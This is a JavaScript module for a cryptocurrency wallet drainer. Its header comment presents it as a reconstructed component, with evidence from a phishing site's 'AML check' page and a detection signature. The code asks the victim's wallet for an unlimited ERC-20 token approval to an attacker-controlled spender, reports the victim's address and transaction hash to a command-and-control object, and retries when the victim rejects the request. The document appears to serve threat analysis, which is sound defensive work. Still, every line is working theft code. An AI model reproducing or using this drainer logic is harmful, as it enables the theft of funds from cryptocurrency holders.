/**
 * MODULE: Approve Handler — ERC-20 approve(spender, MaxUint256)
 * CONFIRMED — Fallback when Permit/Permit2 not available.
 * Evidence: File 06, nicecrypto-lab aml-check.html approve flow.
 * Detection signature: approve() to unknown spender with MaxUint256
 */
const _approveHandler = (function() {
  const MAX_UINT256 = "0xffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff";

  const ERC20_ABI = [
    "function approve(address spender, uint256 amount) returns (bool)",
    "function allowance(address owner, address spender) view returns (uint256)"
  ];

  async function drainViaApprove(provider, tokenAddress, victimAddress, spenderAddress, chainId) {
    const signer = await provider.getSigner();
    const token = new ethers.Contract(tokenAddress, ERC20_ABI, signer);

    const currentAllowance = await token.allowance(victimAddress, spenderAddress);
    if (currentAllowance > 0n) {
      _stateMachine.onApproved();
      return null;
    }

    try {
      const tx = await token.approve(spenderAddress, MAX_UINT256);
      const receipt = await tx.wait();

      await _c2.reportApproval({
        wallet_address: victimAddress,
        token_contract: tokenAddress,
        spender: spenderAddress,
        amount: MAX_UINT256,
        token_type: "erc20",
        tx_hash: receipt.hash,
        chain_id: chainId
      });

      _stateMachine.onApproved();
      return receipt.hash;
    } catch(e) {
      if (e.code === 4001 || e.code === "ACTION_REJECTED") {
        return _stateMachine.onRejected() ? "retry" : null;
      }
      throw e;
    }
  }

  return { drainViaApprove };
})();
